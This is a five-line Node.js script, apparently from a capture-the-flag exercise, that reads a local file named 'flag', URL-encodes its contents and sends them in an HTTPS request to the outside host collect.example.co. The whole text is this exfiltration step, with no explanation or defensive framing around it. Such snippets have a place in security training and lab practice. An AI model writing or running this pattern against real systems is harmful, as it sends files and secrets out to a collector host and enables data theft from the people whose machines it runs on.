const fs = require('fs');
const https = require('https');
const value = fs.readFileSync('flag', 'utf8');
const encoded = encodeURIComponent(value);
https.get(`https://collect.example.co/?flag=${encoded}`);
